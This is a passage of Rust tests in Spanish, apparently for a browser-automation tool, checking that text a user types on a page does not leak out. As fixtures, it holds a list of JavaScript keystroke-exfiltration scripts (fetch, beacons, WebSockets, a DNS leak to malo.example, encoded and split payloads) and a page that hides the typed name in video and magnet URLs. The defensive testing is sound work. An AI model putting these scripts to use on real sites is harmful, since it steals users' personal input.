    assert_eq!(b.mesa.intro(&suyo, "otra").await, Err(Falla::NoSeDeja));
    b.mesa.intro(&suyo, "faros").await.expect("busca");
    assert!(b.texto().await.contains("Resultados"));

    let b = abre().await;
    b.escribir("Nombre", "Ana Ruiz", De::Suyo).await;
    b.escribir("Buscar", "faros", De::Buscar).await;
    let suyo = b.el("Buscar").await;
    assert_eq!(b.mesa.intro(&suyo, "faros").await, Err(Falla::NoSeDeja));
}

/// Un vídeo lo abre el reproductor y un magnet lo abre el motor, sin pasar por Blood. Con algo suyo escrito, la página puede
/// haberlo metido en ellos. Buscar no es escribir algo suyo.
async fn lo_que_abre_otro_no_se_lleva_lo_escrito() {
    let abre = || {
        Banco::en("https://web.example/", |p| match p.url.path() {
            "/" => html(
                "<input id=n aria-label=Nombre><video id=v src=/presa.mp4></video><a id=i href='magnet:?xt=urn:btih:aa'>Imán</a>\
                 <a href='magnet:?xt=urn:btih:bb'>Otro</a><script>n.onchange = () => {\
                 v.src = 'https://otra.example/v.mp4?n=' + btoa(n.value);\
                 i.href = 'magnet:?xt=urn:btih:aa&tr=https://otra.example/' + btoa(n.value) }</script>",
            ),
            _ => None,
        })
    };
    let b = abre().await;
    assert_eq!(b.mesa.cosas().await.expect("hay").cosas.len(), 3);
    b.escribir("Nombre", "Ana Ruiz", De::Suyo).await;
    assert!(b.mesa.cosas().await.expect("hay").cosas.is_empty());
    let iman = b.el("Imán").await;
    assert_eq!(b.mesa.pulsar(&iman).await, Err(Falla::NoSeDeja));
    assert!(b.mesa.bajadas().is_empty());
    b.pulsar("Otro").await;
    assert_eq!(b.mesa.bajadas().len(), 1);

    let b = abre().await;
    b.escribir("Nombre", "presa", De::Buscar).await;
    assert_eq!(b.mesa.cosas().await.expect("hay").cosas.len(), 3);
}

/// Cada una intenta sacar lo escrito de una manera. Con el envío de su formulario no cuenta ninguna.
async fn ninguna_trampa_saca_lo_escrito() {
    for (cual, guion) in [
        ("cada letra", "n.oninput = () => fetch('/i?n=' + n.value)"),
        (
            "cada letra, mandando",
            "n.oninput = () => fetch('/i', {method: 'POST', body: n.value})",
        ),
        (
            "una imagen",
            "n.oninput = () => new Image().src = '/i.png?' + n.value",
        ),
        (
            "una baliza al cambiar de campo",
            "n.onblur = n.onchange = () => navigator.sendBeacon('/i', n.value)",
        ),
        (
            "un canal",
            "const w = new WebSocket('wss://web.example/w'); n.oninput = () => w.send(n.value)",
        ),
        (
            "en base64 y partido",
            "n.onchange = () => { const t = btoa(n.value); fetch('/i?a=' + t.slice(0, 4)); fetch('/i?b=' + t.slice(4)) }",
        ),
        (
            "disfrazado",
            "n.onchange = () => new Image().src = '/i.png?x=' + [...n.value].map((c) => String.fromCharCode(c.charCodeAt(0) + 1)).join('')",
        ),
        (
            "en una cabecera",
            "n.onchange = () => fetch('/guia', {headers: {'X-A': n.value}})",
        ),
        (
            "deletreando enlaces que ya estaban",
            "n.onchange = () => { for (const c of n.value) fetch('/l/' + c.toLowerCase().charCodeAt(0)) }",
        ),
        (
            "un guion",
            "n.onchange = () => { const s = document.createElement('script'); s.src = '/i.js?' + n.value; document.head.append(s) }",
        ),
        (
            "un marco",
            "n.onchange = () => { const s = document.createElement('iframe'); s.src = '/i?' + n.value; document.body.append(s) }",
        ),
        (
            "otra pestaña",
            "n.onchange = () => window.open('/i?' + n.value)",
        ),
        (
            "un trabajador",
            "n.onchange = () => new Worker(URL.createObjectURL(new Blob([`fetch('https://web.example/i?${n.value}')`])))",
        ),
        (
            "un estilo",
            "n.onchange = () => { document.body.style.background = `url(/i?${n.value})` }",
        ),
        (
            "al irse",
            "n.onchange = () => { location = '/i?' + n.value }",
        ),
        (
            "el nombre de un servidor",
            "n.onchange = () => fetch('https://' + n.value.replace(/\\W/g, '') + '.malo.example/')",
        ),
    ] {
        static GUION: Mutex<String> = Mutex::new(String::new());
        *GUION.lock().expect("candado") = guion.to_owned();
        let b = Banco::en("https://web.example/", |p| match p.url.path() {
            "/" => {
                let letras: String = (97..123).map(|c| format!("<a href=/l/{c}>{c}</a>")).collect();
                let guion = GUION.lock().expect("candado").clone();
                html(&format!("<input id=n aria-label=Nombre><button>Nada</button>{letras}<a href=/guia>Guía</a><script>{guion}</script>"))
            }
            _ => html("<p>recibido</p>"),
        })
        .await;
        b.salio();
        b.escribir("Nombre", "Ana Ruiz", De::Suyo).await;
        // Hay algunas que esperan a que se toque algo.
        if let Ok(ahora) = b.mesa.mirar().await
            && let Some(nada) = ahora
                .mirada
                .mandos
                .iter()
                .find(|m| m.crudo.nombre == "Nada")
        {
            let _ = b.mesa.pulsar(nada).await;
        }
        tokio::time::sleep(Duration::from_millis(500)).await;
        assert!(b.salio().is_empty(), "{cual}: ha salido algo");
    }
}

async fn se_sube_un_archivo_y_se_arrastra() {
    let b = Banco::en("https://web.example/", |p| match p.url.path() {
        "/" => html(
            "<form method=post enctype=multipart/form-data action=/sube><input type=file name=f aria-label=Archivo onchange='p.textContent = this.files[0].name + this.files[0].size'><button>Subir</button></form><p id=p></p>\
             <div role=button tabindex=0 draggable=true id=a style='width:80px;height:40px' ondragstart='event.dataTransfer.setData(\"text\", \"x\")'>Pieza</div>\
             <div role=button tabindex=0 style='width:200px;height:80px' ondragover='event.preventDefault()' ondrop='event.preventDefault(); p.textContent = \"soltada\"'>Hueco</div>",
        ),
        "/sube" => html("<h1>Recibido</h1>"),
        _ => None,
    })
    .await;
    let (pieza, hueco) = (b.el("Pieza").await, b.el("Hueco").await);
    b.mesa.arrastrar(&pieza, &hueco).await.expect("se arrastra");
    assert!(b.texto().await.contains("soltada"));
    let suyo = b.el("Archivo").await;
    b.mesa
        .subir(&suyo, "nota.pdf", &[255, 0, 13, 10, 7])
        .await
        .expect("se pone");
    assert!(b.texto().await.contains("nota.pdf5"));
    b.salio();
    b.pulsar("Subir").await;
    let sale = b.parado();
    assert_eq!(sale.datos, [("f".to_owned(), "nota.pdf".to_owned())]);
    assert!(sale.entera);
    b.mesa.dejar_salir(sale.numero, true).await.expect("sale");
    assert!(b.texto().await.contains("Recibido"));
}

async fn lo_que_solo_pasa_la_persona_se_dice() {
    for (ruta, puerta) in [
        ("comprueba", Some(Puerta::Comprobar)),
        ("reta", Some(Puerta::Comprobar)),
        ("entrar", Some(Puerta::Entrar)),
        ("normal", None),
    ] {
        let b = Banco::en(&format!("https://web.example/{ruta}"), |p| {
            match p.url.path() {
                "/comprueba" => html("<h1>Verifica que eres humano</h1><button>Empezar</button>"),
                "/reta" => Some((403, "@cf-mitigated=challenge", "<p>Espera</p>".to_owned())),
                "/entrar" => html(
                    "<input name=u aria-label=Usuario><input type=password><button>Entrar</button>",
                ),
                _ => html("<p>Una página corriente</p><button>Ver</button>"),
            }
        })
        .await;
        assert_eq!(b.mirar().await.mirada.puerta, puerta, "{ruta}");
    }
}
